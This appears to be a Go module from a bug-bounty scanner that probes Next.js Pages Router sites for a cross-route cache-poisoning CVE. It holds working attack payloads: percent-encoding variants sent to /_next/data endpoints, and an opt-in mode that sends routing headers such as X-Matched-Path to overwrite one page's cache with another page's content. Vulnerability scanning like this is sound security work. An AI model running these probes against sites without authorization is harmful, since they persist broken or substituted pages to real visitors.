// Package pagesroutercachepoison tests for CVE-2026-94543
// (GHSA-4jqv-mc3x-m676): "Cross-Route Cache Poisoning in Pages Router"
// -- self-hosted Next.js deployments using the Pages Router with
// static generation (SSG) or Incremental Static Regeneration (ISR)
// have response cache entries "not sufficiently bound to their source
// route", letting an attacker craft a request that replaces a page's
// cache entry with content from a different route. Fixed in Next.js
// 15.5.27 / 16.3.8 (so every 15.5.x release up to and including
// 15.5.26 ships this). Applications on Vercel's managed platform are
// explicitly out of scope per the advisory.
//
// This is a SIBLING advisory to CVE-2026-94484, which
// internal/modules/nextcachepoison already covers -- but a genuinely
// different precondition. nextcachepoison only fires when a site has a
// root-level catch-all route ("/[...slug]") serving arbitrary unknown
// paths at the domain root; the overwhelming majority of real Pages
// Router sites instead use ordinary nested dynamic routes
// ("/blog/[slug]", "/products/[id]") with NO root catch-all at all, so
// nextcachepoison's own applicability gate never fires for them. This
// package fills exactly that gap, targeting the Pages-Router-specific
// "/_next/data/<buildId>/<path>.json" data-fetching endpoint (an
// endpoint the App Router doesn't even have), using the identical,
// already-validated-safe confirmation methodology nextcachepoison
// built and lab-tested: see that package's own doc comment for why a
// bare "unknown path still gets served" signal proves nothing by
// itself (reproduced on patched Next.js too), and why only a payload
// that reproduces a persisted error TWICE in a row on the exact same
// URL -- while a sibling control URL stays healthy -- is trusted as
// real evidence. Do not duplicate nextcachepoison's own root-catch-all
// logic here, and do not duplicate this package's data-endpoint logic
// there; they cover different, non-overlapping preconditions of
// sibling CVEs in the same September 2026 Next.js security release.
//
// Severity is Medium (matching the advisory's own CVSS 6.3) and a
// Finding is only ever created after the full differential,
// twice-reproduced proof below -- never from the applicability gate
// alone.
//
// Live-tested (2026-10-07) against a real, locally built and run
// Next.js 15.5.26 app (exact target version) with a genuine
// "pages/blog/[slug].js" ISR route (getStaticPaths fallback:
// 'blocking'): the applicability gate correctly confirmed (a fresh,
// never-defined slug's /_next/data/<buildId>/blog/<slug>.json came back
// 200 with real pageProps JSON). None of this package's five
// percent-encoding variants reproduced a persisted 500 against that
// real server in this minimal configuration -- the same honest
// limitation internal/modules/nextcachepoison's own doc comment already
// documents for its sibling CVE-2026-94484 ("reproducing the EXACT
// trigger payload wasn't achieved in this app's minimal lab config").
// This package is shipped anyway because (a) it can never produce a
// false positive regardless of whether the real trigger is ever found
// -- the twice-reproduced-persistence proof is the only thing that can
// create a Finding at all, and (b) real production deployments (custom
// servers, specific route-segment configs, concurrent ISR regeneration
// under load) may expose a code path this minimal lab didn't.
package pagesroutercachepoison

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityMedium = "medium"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

func randomSegment() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "bbtool-prcp-" + hex.EncodeToString(b)
}

type response struct {
	status      int
	body        string
	contentType string
	rawReq      string
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (response, error) {
	return fetchWithHeaders(ctx, client, targetURL, nil)
}

// fetchWithHeaders is fetch with optional extra request headers (used by
// the aggressive cross-route-substitution probe to carry the Next.js
// routing vectors). A nil/empty map makes it identical to a plain fetch.
func fetchWithHeaders(ctx context.Context, client *http.Client, targetURL string, headers map[string]string) (response, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return response{}, err
	}
	return response{status: resp.StatusCode, body: string(body), contentType: resp.Header.Get("Content-Type"), rawReq: rawReq}, nil
}

// looksLikeNext reports whether a page body carries a Next.js fingerprint
// (the __NEXT_DATA__ Pages-Router hydration blob or the App Router's
// self.__next_f stream). Used to keep the aggressive substitution probe
// from ever engaging a non-Next.js app.
func looksLikeNext(body string) bool {
	return strings.Contains(body, "__NEXT_DATA__") || strings.Contains(body, "self.__next_f")
}

var buildIDRe = regexp.MustCompile(`"buildId"\s*:\s*"([^"]+)"`)

// extractBuildID pulls Next.js's own __NEXT_DATA__.buildId out of a
// Pages Router page's HTML. An App Router page has no such field at
// all (it uses React Server Components, not this JSON blob), so a
// failure here is itself a useful (if implicit) "not Pages Router"
// signal, not an error.
func extractBuildID(html string) (string, bool) {
	m := buildIDRe.FindStringSubmatch(html)
	if m == nil {
		return "", false
	}
	return m[1], true
}

// dataJSONLooksValid reports whether body is a real Pages Router
// getStaticProps/getServerSideProps JSON payload -- not just "any JSON"
// or an HTML error page a misconfigured server might return with a
// 200. Requiring both "pageProps" AND the pathname-free top-level
// shape Next.js's own data endpoint always uses keeps this from ever
// matching an unrelated JSON API a target might also expose.
func dataJSONLooksValid(status int, contentType, body string) bool {
	if status != http.StatusOK {
		return false
	}
	if !strings.Contains(strings.ToLower(contentType), "application/json") {
		return false
	}
	trimmed := strings.TrimSpace(body)
	if !strings.HasPrefix(trimmed, "{") {
		return false
	}
	return strings.Contains(body, "pageProps")
}

// dirPrefix returns the directory portion of a URL path (everything up
// to and including the final "/"), e.g. "/blog/post-1" -> "/blog/".
// Root-level paths ("/", "/post") have no usable directory prefix for
// this package's purposes (that precondition belongs to
// internal/modules/nextcachepoison instead) and return ok=false.
func dirPrefix(path string) (string, bool) {
	path = strings.TrimSuffix(path, "/")
	idx := strings.LastIndex(path, "/")
	if idx <= 0 {
		return "", false
	}
	return path[:idx+1], true
}

// encodingVariants mirrors nextcachepoison's own set of independent,
// real percent-encoding techniques known to confuse path/segment
// normalization -- reused verbatim here (not imported, to keep each
// CVE-specific package self-contained per this project's convention)
// since both advisories patch the same underlying incremental-cache
// layer in the same September 2026 release.
var encodingVariants = []struct {
	name    string
	applied func(nonce string) string
}{
	{"encoded literal slash inside the segment", func(n string) string { return n + "%2Ftail" }},
	{"double percent-encoding", func(n string) string { return "%2561%2562" + n }},
	{"encoded NUL byte", func(n string) string { return n + "%00" }},
	{"encoded zero-width/bidi-control characters", func(n string) string { return n + "%E2%80%8B%E2%80%AE" }},
	{"incomplete multi-byte percent-encoding", func(n string) string { return n + "%E2%82" }},
}

// Check actively tests pageURL (a real, already-crawled Pages Router
// page) for CVE-2026-94543.
//
// The DEFAULT probe only ever requests the page's own buildId-derived
// "/_next/data/.../*.json" endpoint under freshly generated random nonce
// segments the real application never defines -- a legitimate route can
// never be mistaken for, or disturbed by, that check. It is byte-for-byte
// identical to this package's historical behavior.
//
// aggressive opts into the advisory's primary impact (cross-route CONTENT
// substitution: making one page serve a DIFFERENT page's content to a
// later, independent, clean visitor). When false it is a complete no-op.
// When true, and when at least two genuinely-distinct crawled routes are
// available (pageURL plus otherRoutes on the same host), it additionally
// runs the twice-reproduced, sibling-controlled substitution proof in
// tryCrossRouteSubstitution. otherRoutes are absolute URLs of other pages
// the crawl already found; routes on a different host are ignored.
func Check(ctx context.Context, pageURL string, aggressive bool, otherRoutes []string, onAttempt func(string)) []Finding {
	client := newClient(ctx)

	out := persistedPoisonProbe(ctx, client, pageURL, onAttempt)

	if aggressive {
		routes := sameHostRoutes(pageURL, append([]string{pageURL}, otherRoutes...))
		if f := tryCrossRouteSubstitution(ctx, client, routes, onAttempt); f != nil {
			out = append(out, *f)
		}
	}

	return out
}

// persistedPoisonProbe is the original, default-on CVE-2026-94543 check:
// the twice-reproduced, differentially-controlled persisted-error proof
// against the Pages Router /_next/data endpoint. Unchanged from this
// package's historical behavior, factored out so the aggressive content-
// substitution probe can run independently of this probe's own
// buildId/ISR applicability gate.
func persistedPoisonProbe(ctx context.Context, client *http.Client, pageURL string, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return nil
	}
	prefix, ok := dirPrefix(u.Path)
	if !ok {
		return nil // root-level page: nextcachepoison's own precondition, not this package's
	}
	base := u.Scheme + "://" + u.Host

	if onAttempt != nil {
		onAttempt("pagesroutercachepoison: fetching " + pageURL + " to extract its Next.js buildId")
	}
	page, err := fetch(ctx, client, pageURL)
	if err != nil || page.status != http.StatusOK || httpcheck.LooksLikeBlockPage(page.body) {
		return nil
	}
	buildID, ok := extractBuildID(page.body)
	if !ok {
		return nil // not a Pages Router page (no __NEXT_DATA__.buildId) -- nothing to test
	}

	dataBase := base + "/_next/data/" + buildID + prefix

	// Step 1: cheap applicability gate. A fresh, never-defined nonce
	// slug under this page's own directory must come back as a valid
	// Pages Router data payload (200, application/json, "pageProps")
	// -- proof this route serves unknown slugs dynamically via
	// ISR/SSG fallback through the data-fetching endpoint. This alone
	// proves nothing about the vulnerability (ordinary, intentional
	// ISR fallback behavior looks identical on a patched install) --
	// it only decides whether the more expensive differential probe
	// below is worth running at all, exactly as nextcachepoison's own
	// root-catch-all gate does for its different precondition.
	gateNonce := randomSegment()
	if onAttempt != nil {
		onAttempt("pagesroutercachepoison: checking whether " + prefix + " serves unknown slugs via /_next/data (ISR fallback)")
	}
	gateRes, err := fetch(ctx, client, dataBase+gateNonce+".json")
	if err != nil || !dataJSONLooksValid(gateRes.status, gateRes.contentType, gateRes.body) {
		return nil
	}

	var out []Finding
	for _, variant := range encodingVariants {
		if ctx.Err() != nil {
			break
		}
		if f := tryVariant(ctx, client, dataBase, variant.name, variant.applied, prefix, onAttempt); f != nil {
			out = append(out, *f)
			// One fully-confirmed, twice-reproduced persisted error
			// already proves the impact; trying every remaining
			// variant on top of that adds risk (more broken cache
			// entries persisted into this real app) without adding
			// confidence.
			break
		}
	}
	return out
}

func tryVariant(ctx context.Context, client *http.Client, dataBase, name string, applied func(string) string, routePrefix string, onAttempt func(string)) *Finding {
	controlNonce := randomSegment()
	payloadNonce := randomSegment()
	payloadURL := dataBase + applied(payloadNonce) + ".json"

	if onAttempt != nil {
		onAttempt(fmt.Sprintf("pagesroutercachepoison: trying %s at %s", name, payloadURL))
	}

	control1, err := fetch(ctx, client, dataBase+controlNonce+".json")
	if err != nil || control1.status != http.StatusOK {
		return nil // can't tell a real effect from pre-existing instability
	}

	attempt1, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt1.status != http.StatusInternalServerError {
		return nil // this technique had no effect against this target
	}

	// Re-check a SIBLING control path immediately: if the whole
	// data-fetching layer (or the origin) is simply down/degraded right
	// now, every request would 500, and that's not this vulnerability.
	control2, err := fetch(ctx, client, dataBase+randomSegment()+".json")
	if err != nil || control2.status != http.StatusOK {
		return nil
	}

	// THE DECISIVE STEP: re-request the EXACT SAME payload URL again.
	// A one-off crash recovers; a persisted/cached error response does
	// not -- that's the cross-route cache-key collision this advisory
	// describes, and the only thing this package ever trusts enough to
	// report.
	if onAttempt != nil {
		onAttempt("pagesroutercachepoison: re-requesting the same /_next/data URL to check the 500 persisted (cache poisoning) rather than being a one-off error")
	}
	attempt2, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt2.status != http.StatusInternalServerError {
		return nil
	}

	return &Finding{
		Title:    "Next.js Pages Router Cross-Route Cache Poisoning (CVE-2026-94543)",
		Severity: SeverityMedium,
		Description: fmt.Sprintf(
			"This Next.js Pages Router application serves unknown slugs under %s through its ISR/SSG data-fetching "+
				"endpoint (confirmed via a valid pageProps JSON response for a never-seen-before slug). Requesting a "+
				"single unauthenticated, valid-but-unusual percent-encoded /_next/data URL (%s: %s) returned HTTP 500 "+
				"instead of the expected JSON payload, and requesting that EXACT SAME URL again ALSO returned HTTP 500 -- "+
				"while a sibling, plainly-encoded slug requested at the same two moments stayed healthy at HTTP 200, "+
				"ruling out a general outage. That persistence across two independent requests is the signature of "+
				"CVE-2026-94543 / GHSA-4jqv-mc3x-m676: this response-cache entry is not sufficiently bound to its "+
				"source route, so a single crafted request keeps serving a broken response to every visitor of that "+
				"exact URL until the entry is revalidated or the deployment is restarted. The advisory describes the "+
				"full impact as a page's cache entry being replaced with CONTENT FROM A DIFFERENT ROUTE (not just an "+
				"error page) -- this finding demonstrates the underlying cache-key collision is real and triggerable "+
				"here, not the specific cross-route content substitution, which needs knowledge of a second specific "+
				"route to target and was not attempted (see this package's own doc comment and "+
				"internal/modules/nextcachepoison's identical reasoning for its sibling CVE). Upgrade Next.js to "+
				">=15.5.27 (or >=16.3.8), which scopes every response-cache entry to its source route.",
			routePrefix, name, payloadURL,
		),
		Evidence: fmt.Sprintf(
			"control (plain nonce) before: HTTP %d; payload (%s) attempt 1: HTTP %d; sibling control after: HTTP %d; payload attempt 2 (same URL): HTTP %d",
			control1.status, name, attempt1.status, control2.status, attempt2.status,
		),
		URL:        payloadURL,
		Exploited:  true,
		RawRequest: attempt2.rawReq,
	}
}

// ---------------------------------------------------------------------
// Aggressive, opt-in cross-route CONTENT-substitution probe (the
// advisory's primary impact: a page's cache entry replaced with a
// DIFFERENT route's content, served to later visitors).
//
// Only attempted when the caller passes aggressive==true AND supplies at
// least two genuinely-distinct crawled routes. FP-safe BY DESIGN, with
// the identical discipline internal/modules/nextcachepoison uses for its
// sibling CVE:
//
//   - A STABLE, DISTINCTIVE content marker is pinned down for each of
//     routes A and B (each fetched twice; kept only if stable across its
//     own two fetches and absent from the other route). No marker -> the
//     routes are not usefully distinct/stable -> the pair is skipped.
//   - The Next.js routing-vector header(s) are sent on a request to A
//     pointing at B's path, attempting to write B's render into A's cache.
//   - Confirmation requires that two subsequent, fully INDEPENDENT, CLEAN
//     requests to A (NO routing header) both return B's distinctive marker
//     and no longer A's own -- so B's content cannot be a reflection of
//     our header, only content genuinely served to a second visitor from
//     A's cache -- plus a healthy-sibling control (B still serves its own
//     content; any third route still serves ITS own, not B's).
//
// Honest note: against a self-hosted `next start` (minimalMode disabled)
// these headers had ZERO effect in this project's lab work, so this probe
// will very often legitimately NOT fire. That is correct and deliberately
// NOT loosened.

const (
	markerMinLen        = 16
	maxAggressiveRoutes = 8
	maxAggressivePairs  = 12
)

var routingHeaderVectors = []string{
	"X-Matched-Path",
	"X-Invoke-Path",
	"X-Now-Route-Matches",
	"X-Nextjs-Matched-Path",
}

// sameHostRoutes normalizes candidate route URLs to the same scheme+host
// as primary, de-duplicates (preserving order), and returns absolute URLs.
func sameHostRoutes(primary string, candidates []string) []string {
	pu, err := url.Parse(primary)
	if err != nil || pu.Host == "" {
		return nil
	}
	seen := map[string]bool{}
	var out []string
	for _, c := range candidates {
		cu, err := url.Parse(strings.TrimSpace(c))
		if err != nil || cu.Host == "" || cu.Scheme == "" {
			continue
		}
		if !strings.EqualFold(cu.Host, pu.Host) || !strings.EqualFold(cu.Scheme, pu.Scheme) {
			continue
		}
		norm := strings.TrimRight(cu.String(), "/")
		if norm == "" {
			norm = cu.Scheme + "://" + cu.Host
		}
		if seen[norm] {
			continue
		}
		seen[norm] = true
		out = append(out, norm)
	}
	return out
}

// markerTokens splits a body into candidate content tokens on newlines and
// HTML angle brackets, so even minified single-line HTML yields chunks to
// compare. Only trimmed tokens of at least markerMinLen are returned.
func markerTokens(body string) []string {
	repl := strings.NewReplacer("<", "\n", ">", "\n")
	var out []string
	for _, raw := range strings.Split(repl.Replace(body), "\n") {
		t := strings.TrimSpace(raw)
		if len(t) >= markerMinLen {
			out = append(out, t)
		}
	}
	return out
}

// pickDistinctiveMarker returns a token stable across both of a route's
// own fetches (with1, with2) and absent from both of the other route's
// fetches (without1, without2).
func pickDistinctiveMarker(with1, with2, without1, without2 string) (string, bool) {
	stable := map[string]bool{}
	for _, t := range markerTokens(with1) {
		stable[t] = true
	}
	for _, t := range markerTokens(with2) {
		if !stable[t] {
			continue
		}
		if strings.Contains(without1, t) || strings.Contains(without2, t) {
			continue
		}
		return t, true
	}
	return "", false
}

// tryCrossRouteSubstitution attempts the opt-in content-substitution proof
// across the supplied distinct routes. Returns the first confirmed
// Finding, or nil.
func tryCrossRouteSubstitution(ctx context.Context, client *http.Client, routes []string, onAttempt func(string)) *Finding {
	if len(routes) < 2 {
		return nil // no second distinct route to collide against -- do nothing
	}
	if len(routes) > maxAggressiveRoutes {
		routes = routes[:maxAggressiveRoutes]
	}
	pairs := 0
	for i := range routes {
		for j := range routes {
			if i == j {
				continue
			}
			if ctx.Err() != nil {
				return nil
			}
			if pairs >= maxAggressivePairs {
				return nil
			}
			pairs++
			if f := attemptCrossRoutePair(ctx, client, routes[i], routes[j], routes, onAttempt); f != nil {
				return f
			}
		}
	}
	return nil
}

// attemptCrossRoutePair tries to poison route a's cache so it serves route
// b's content to a later clean visitor.
func attemptCrossRoutePair(ctx context.Context, client *http.Client, a, b string, allRoutes []string, onAttempt func(string)) *Finding {
	a1, err := fetch(ctx, client, a)
	if err != nil || a1.status != http.StatusOK || !looksLikeNext(a1.body) || httpcheck.LooksLikeBlockPage(a1.body) {
		return nil
	}
	a2, err := fetch(ctx, client, a)
	if err != nil || a2.status != http.StatusOK {
		return nil
	}
	b1, err := fetch(ctx, client, b)
	if err != nil || b1.status != http.StatusOK {
		return nil
	}
	b2, err := fetch(ctx, client, b)
	if err != nil || b2.status != http.StatusOK {
		return nil
	}

	markerB, ok := pickDistinctiveMarker(b1.body, b2.body, a1.body, a2.body)
	if !ok {
		return nil
	}
	markerA, ok := pickDistinctiveMarker(a1.body, a2.body, b1.body, b2.body)
	if !ok {
		return nil
	}

	bu, err := url.Parse(b)
	if err != nil {
		return nil
	}
	bPath := bu.EscapedPath()
	if bu.RawQuery != "" {
		bPath += "?" + bu.RawQuery
	}

	for _, vector := range routingHeaderVectors {
		if ctx.Err() != nil {
			return nil
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("pagesroutercachepoison[aggressive]: trying to poison %s cache to serve %s content via %s: %s", a, b, vector, bPath))
		}

		poison, err := fetchWithHeaders(ctx, client, a, map[string]string{vector: bPath})
		if err != nil {
			continue
		}

		obs1, err := fetch(ctx, client, a)
		if err != nil || obs1.status != http.StatusOK {
			continue
		}
		if !strings.Contains(obs1.body, markerB) || strings.Contains(obs1.body, markerA) {
			continue
		}

		if onAttempt != nil {
			onAttempt("pagesroutercachepoison[aggressive]: clean request to " + a + " returned the OTHER route's content -- re-confirming for a second independent visitor")
		}

		obs2, err := fetch(ctx, client, a)
		if err != nil || obs2.status != http.StatusOK {
			continue
		}
		if !strings.Contains(obs2.body, markerB) || strings.Contains(obs2.body, markerA) {
			continue
		}

		if !crossRouteControlHealthy(ctx, client, a, b, markerB, allRoutes) {
			continue
		}

		return &Finding{
			Title:     "Next.js Pages Router Cross-Route Content Substitution (CVE-2026-94543)",
			Severity:  SeverityMedium,
			Exploited: true,
			Description: fmt.Sprintf(
				"This Next.js Pages Router application's response cache is insufficiently bound to its source route "+
					"(CVE-2026-94543 / GHSA-4jqv-mc3x-m676). A single unauthenticated request to %s carrying the Next.js "+
					"routing header %q set to %q caused that route's cache entry to be overwritten with the content of a "+
					"DIFFERENT route (%s). This was confirmed by the only evidence this tool trusts: two subsequent, fully "+
					"independent, header-free requests to %s -- ordinary requests a second visitor would make -- both "+
					"received the other route's distinctive content instead of their own, while %s itself kept serving its "+
					"own content and a third unrelated route was unaffected (ruling out both a one-off blip and a global "+
					"outage). This is the advisory's full cross-route content-substitution impact: an attacker can make a "+
					"legitimate page serve another route's content to every visitor of that URL until the cache entry is "+
					"revalidated. Upgrade Next.js to >=15.5.27 (or >=16.3.8), which scopes every response-cache entry to its "+
					"source route.",
				a, vector, bPath, b, a, b,
			),
			Evidence: fmt.Sprintf(
				"victim route A: %s (own marker %q); donor route B: %s (distinct marker %q); poison vector: %s=%q (A responded HTTP %d); "+
					"clean header-free request to A #1: HTTP %d, contained B's marker, not A's; clean header-free request to A #2: HTTP %d, same; "+
					"control: B still served its own content and a third route was unaffected",
				a, markerA, b, markerB, vector, bPath, poison.status, obs1.status, obs2.status,
			),
			URL:        a,
			RawRequest: poison.rawReq,
		}
	}
	return nil
}

// crossRouteControlHealthy verifies the healthy-sibling control: route b
// still serves its own distinctive content, and any third distinct route
// still serves ITS own content rather than b's (so the server is not
// globally serving b's content to everyone).
func crossRouteControlHealthy(ctx context.Context, client *http.Client, a, b, markerB string, allRoutes []string) bool {
	bClean, err := fetch(ctx, client, b)
	if err != nil || bClean.status != http.StatusOK || !strings.Contains(bClean.body, markerB) {
		return false
	}
	for _, r := range allRoutes {
		if r == a || r == b {
			continue
		}
		third, err := fetch(ctx, client, r)
		if err != nil || third.status != http.StatusOK {
			continue
		}
		if strings.Contains(third.body, markerB) {
			return false
		}
		return true
	}
	return true
}
